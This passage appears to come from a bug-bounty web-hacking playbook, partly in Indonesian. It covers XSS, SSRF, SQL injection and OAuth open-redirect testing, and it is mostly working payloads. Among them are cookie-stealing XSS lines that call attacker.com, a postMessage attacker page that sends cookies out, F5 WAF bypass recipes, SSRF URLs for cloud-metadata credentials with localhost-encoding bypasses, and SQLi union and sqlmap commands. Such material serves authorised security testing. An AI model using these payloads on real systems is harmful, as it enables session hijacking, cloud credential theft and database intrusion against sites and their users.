## 3. XSS — CROSS-SITE SCRIPTING

> DOM-XSS/clobbering/postMessage: load `hunt-dom`.

### Stored XSS (highest impact)
```
Input: "<script>document.location='https://attacker.com/c?c='+document.cookie</script>"
Any user viewing page executes attacker JS → cookie theft → session hijack
```

### DOM XSS Sinks (grep for these)
```javascript
innerHTML = userInput           // HIGH RISK
outerHTML = userInput
document.write(userInput)
eval(userInput)
setTimeout(userInput, ...)      // string form
element.src = userInput         // JavaScript URI possible
location.href = userInput
```

> **postMessage is a DOM XSS source** — same sinks above (innerHTML, eval, etc.) become reachable when fed by `addEventListener("message", ...)` without proper `event.origin` validation. See **postMessage Testing** below.

### XSS Bypass Techniques
```javascript
// CSP bypass — unsafe-inline blocked
<img src=x onerror="fetch('https://attacker.com?d='+btoa(document.cookie))">
// Angular template injection
{{constructor.constructor('alert(1)')()}}
// mXSS — mutation-based
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

> **WAF yang menolak `onload=` / `alert(` — dua lapis bypass (kasus F5 ASM, 2026-11-05):**
> 1. **Oversize-param scan skip** — ASM sigs hanya memindai byte awal nilai param: pad `A`×6000 sebelum payload membuat `"><svg onload=top.alert(1)>` terekko utuh (pola yang 403 di URL pendek).
> 2. **De-fang regex dengan objek-prefix** — `top.alert(1)` / `window.alert` / `document.title` tidak menandai `=alert(` dari sig; tetap valid JS dan dieksekusi.
> Diagnostic penting: 403 block-page = sig biasa (`on\w+\s*=`, `<script>`); **koneksi putus (hang/RST) = sig `alert(` bersifat drop** — kedua-duanya catat di DEADENDS.
> Encoding-dead-end: F5 decode URL berlapis + entity HTML (`%3D`, `%253D`, `&#61;`, whitespace/tab/LF sebelum `=`) — JANGAN buang waktu di sana; coba mulai dari big-size dan prefix-object. Detail+prosedur: `security-arsenal` (F5 section).

### XSS Chains (escalate to High/Critical)
- XSS + sensitive page (banking/admin) = High
- XSS + CSRF token theft = CSRF bypass on critical action
- XSS + service worker = persistent XSS across pages
- XSS + credential theft via fake login form = ATO
- XSS via AI-generated file (PPT/HTML/CSV from attacker JSON/URL) = stored XSS on victim (lihat §11)
- **No JS allowed?** CSS injection can still exfil tokens via attribute selectors — see **CSS Injection**

**WAF bypass for XSS**: Run `tools/waf_encoder.py "<payload>" --class xss` to get 20+ variants (HTML entity, unicode escape, base64-wrapped). Try `<svg onload=eval(atob('...'))>` or `<svg><animate onbegin=alert(1) attributeName=x dur=1s>` when `<script>` is blocked. Probe which chars are allowed by testing individually, then construct payload from unblocked chars.

### postMessage Testing
DOM XSS variant where `window.addEventListener("message", ...)` lacks proper `event.origin` validation. Common on SDK callbacks, OAuth redirect handlers, iframe widgets, chat/analytics scripts — easy to miss because the entry point is **indirect** (no URL parameter, no form field, source-code grep alone doesn't reveal whether the origin check is sound).

**Vulnerable pattern:**
```js
window.addEventListener("message", (e) => {
  // No e.origin check → any page can postMessage in
  document.getElementById("x").innerHTML = e.data
})
```

**Common origin-check bypasses:**

| Weak check | Bypass | Example that passes |
|---|---|---|
| `e.origin.indexOf("trusted")` | substring anywhere | `https://trusted.attacker.com` |
| `e.origin.startsWith("https://trusted")` | suffix attack | `https://trusted.attacker.com` |
| `e.origin.endsWith(".trusted.com")` | infix attack | `https://evil-trusted.com` (no dot prefix) |
| `e.origin === "null"` | sandboxed iframe | `srcdoc`/`sandbox` iframe → origin literally `"null"` |
| Regex with unescaped `.` | `.` matches any char | `/https?:\/\/trusted\.com/` matches `https://trusted-com.evil.com` |
| No check at all | (just listen) | Any origin |

**Finding listeners:**
```js
// DevTools console (Chromium) — list every message listener registered on window
getEventListeners(window).message
```
```bash
# Source grep when you have JS bundles
grep -rn "addEventListener.*['\"]message['\"]" --include="*.js" | grep -v node_modules
```
- Burp extension: **postMessage-tracker** — auto-logs every postMessage with sender origin
- The actual signal is whether the **sink fires**, not whether a listener exists — always confirm with the attacker page below

**Attacker page template:**
```html
<!-- Hosted on attacker.com -->
<iframe src="https://victim.com" id="v"></iframe>
<script>
  document.getElementById('v').onload = () => {
    document.getElementById('v').contentWindow.postMessage(
      '<img src=x onerror=fetch("//attacker.com/?c="+document.cookie)>',
      '*'  // wildcard target — works regardless of origin policy on send
    )
  }
</script>
```

**Chains That Pay:**
```
postMessage -> innerHTML/eval sink -> DOM XSS                          High
postMessage -> OAuth code/state passing -> code theft -> ATO           Critical
postMessage -> localStorage token override -> session manipulation     High
postMessage -> JSON deserialize sink (eval/Function) -> RCE            Critical (rare)
postMessage handler strict-equals origin (no bypass found)             N/A
SDK postMessage with internal-only contract (no public callers)        Info (chain only)
```

**Triage:**
```
Listener missing origin check + reachable XSS sink (innerHTML/eval)   = High/Critical
Listener missing origin check + OAuth code/state flows through it     = Critical (ATO)
Listener present + origin check has substring/regex bypass            = same severity, PoC required
Listener present + strict equality on origin (=== exact match)        = N/A
Listener exists but only logs / no DOM mutation                       = Low/Info
```

---
## 4. SSRF — SERVER-SIDE REQUEST FORGERY

### Injection Points
```
?url=, ?src=, ?redirect=, ?next=, ?image=, ?webhook=, ?callback=
JSON: {"webhook": "http://...", "avatar_url": "http://..."}
SVG: <image href="http://internal">
```

### SSRF Payloads (escalating impact)
```bash
# DNS-only (Informational — insufficient alone)
https://attacker.burpcollaborator.net

# Cloud metadata (Critical on cloud apps)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Internal port scan
http://localhost:6379     # Redis
http://localhost:9200     # Elasticsearch
http://localhost:2375     # Docker API (RCE)
http://localhost:8080     # Admin panel
```

### SSRF IP Bypass Techniques (11 techniques)

| Technique | Example | Notes |
|---|---|---|
| Decimal IP | `http://2130706433` | 127.0.0.1 as decimal |
| Octal IP | `http://0177.0.0.1` | Octal 0177 = 127 |
| Hex IP | `http://0x7f.0x0.0x0.0x1` | Hex representation |
| Short IP | `http://127.1` | Abbreviated notation |
| IPv6 | `http://[::1]` | Loopback in IPv6 |
| IPv6 mapped | `http://[::ffff:127.0.0.1]` | IPv4-mapped IPv6 |
| DNS rebinding | Attacker DNS → internal IP | First check = external, fetch = internal |
| Redirect chain | External URL → 302 to internal | Vercel pattern — check each hop |
| URL parser confusion | `http://attacker.com#@internal` | Parser inconsistency |
| CNAME to internal | Attacker domain → internal hostname | DNS points inward |
| Rare format | `http://[::ffff:0x7f000001]` | Mixed hex IPv6 |
| Packed octal | `http://017700000001` | 127.0.0.1 as **one** octal integer (beda dari dotted `0177.0.0.1`) |
| Packed hex | `http://0x7f000001` | 127.0.0.1 as **one** hex integer |
| Subnet/shorthand | `http://127.0.0.0` / `http://127.1` | beberapa stack men-treat sebagai localhost |
| Wildcard DNS | `http://127.0.0.1.nip.io` | hostname allowlist vs IP blocklist (lihat bawah) |

### Localhost encodings + wildcard DNS (2026)

Filter yang hanya memblokir string `127.0.0.1` / `localhost` sering kalah
pada bentuk **packed** (satu integer) dan pada hostname yang me-resolve ke
IP terlarang:

```
2130706433          # decimal  → 127.0.0.1
017700000001        # packed octal
0x7f000001          # packed hex
127.1               # shorthand
127.0.0.0           # subnet/shorthand tricks
```

**Wildcard DNS (hakluke / nip.io):** `<anything>.<IP>.nip.io` me-resolve ke
`<IP>`. Filter hostname (`allowed.com`) lolos; resolver backend dapat IP internal.

```
http://127.0.0.1.nip.io/
http://2130706433.nip.io/
http://169.254.169.254.nip.io/latest/meta-data/
http://0.0.0.0.nip.io/
http://foo.10.0.0.5.nip.io/
# Varian: sslip.io, xip.io
```

Sumber: Web Security Academy (2026-11-07), hakluke (2026-11-06). Detail:
`hunt-parser-bypass` §6b, `security-arsenal` §SSRF.

### SSRF Impact Chain
- DNS-only = Informational
- Internal service accessible = Medium
- Cloud metadata = High (key exposure)
- Cloud metadata + exfil keys = Critical

**WAF bypass for SSRF**: If WAF blocks `127.0.0.1`/`169.254.169.254`, try packed `2130706433` / `017700000001` / `0x7f000001`, dotted octal/hex, `127.1`, `127.0.0.0`, `[::1]`, `[::ffff:127.0.0.1]`, `127.0.0.1.nip.io` / `169.254.169.254.nip.io` (wildcard DNS, bukan rebind), or `127。0。0。1` (full-width period U+3002). Run payload through `tools/waf_encoder.py "<payload>" --class generic`.

---
## 7. SQL INJECTION

### Detection
```bash
' OR '1'='1
' UNION SELECT NULL--
'; SELECT 1/0--   → divide by zero confirms SQLi

# sqlmap
python3 ~/tools/sqlmap/sqlmap.py -u "https://target.com/search?q=test" --batch --level=3
```

### Grep for Vulnerable Code
```bash
# Python — no placeholder = string concat = vulnerable
grep -rn "execute\|executemany\|raw(" --include="*.py" | grep -v "?"

# JavaScript — string concat in query
grep -rn "\.query(" --include="*.js" --include="*.ts" | grep "\+"

# PHP — variable in raw query
grep -rn "mysql_query\|mysqli_query" --include="*.php" | grep "\$"
```

**WAF bypass for SQLi**: Run `tools/waf_encoder.py "<payload>" --class sqli` for comment-injection (`SE/**/LECT`), MySQL version comment (`/*!50000 UNION*/`), case-mix (`SeLeCt`), operator substitute (`OR`→`||`, `=`→`LIKE`), whitespace swap (`%0a`, `%0b`, `/**/ `). AWS WAF specifically: try `/**/` between every token. ModSecurity: try `/*!50000 UNION*/` + `%0a` space substitution.

### Stack → DBMS (fingerprint before blind testing, or you miss it)
| Tech signal | DBMS | Blind probe |
|---|---|---|
| `.asp`/IIS/ASP.NET | MSSQL | `WAITFOR DELAY '0:0:5'` |
| `.php`/LAMP | MySQL/MariaDB | `SLEEP(5)` |
| Java/Spring, `.jsp` | PG/MSSQL/Oracle | `pg_sleep(5)` / `WAITFOR` / `dbms_pipe.receive_message('a',5)` |
| Python/Rails | PG/MySQL | `pg_sleep(5)` / `SLEEP(5)` |

**Prove it (read-only):** `ORDER BY N` → column count; `0' UNION SELECT NULL,@@version,NULL--` (or `version()` / `current_user`) → readable data = valid finding. Dump one table in a single request: `GROUP_CONCAT` (MySQL) / `STRING_AGG` (MSSQL 2017+, PG) / `LISTAGG` (Oracle). Reading a credentials/config table is reportable on its own — RCE not required (and DB→OS escalation is usually out of BBP scope: only when the DB user is sysadmin/superuser AND host exec is in scope).

---
## 8. OAUTH / OIDC BUGS

### Missing PKCE (Coinbase pattern)
```
Test: GET /oauth2/auth?...&client_id=X (without code_challenge parameter)
Result: If 302 redirect (not error) = PKCE not enforced
Impact: Auth code interception → ATO
```

### State Parameter Bypass (CSRF on OAuth)
```
Start OAuth → don't authorize → capture URL → send to victim
Victim authorizes → their auth code tied to YOUR session → ATO
```

### Open Redirect Bypass Techniques (for OAuth chaining, 11 techniques)

| Technique | Example | Why it works |
|---|---|---|
| @ symbol | `https://legit.com@evil.com` | Browser navigates to evil.com |
| Subdomain abuse | `https://legit.com.evil.com` | evil.com controls subdomain |
| Protocol tricks | `javascript:alert(1)` | XSS via redirect |
| Double encoding | `%252f%252fevil.com` | Decodes to `//evil.com` |
| Backslash | `https://legit.com\@evil.com` | Parsers normalize `\` to `/` |
| Protocol-relative | `//evil.com` | Uses current page's protocol |
| Null byte | `https://legit.com%00.evil.com` | Some parsers truncate at null |
| Unicode IDN | `https://legіt.com` (Cyrillic і) | Visually identical, different domain |
| Data URL | `data:text/html,<script>...` | Direct payload |
| Fragment abuse | `https://legit.com#@evil.com` | Inconsistent parsing |
| Redirect + OAuth | `target.com/callback?redirect_uri=..` | Redirect endpoint |

---
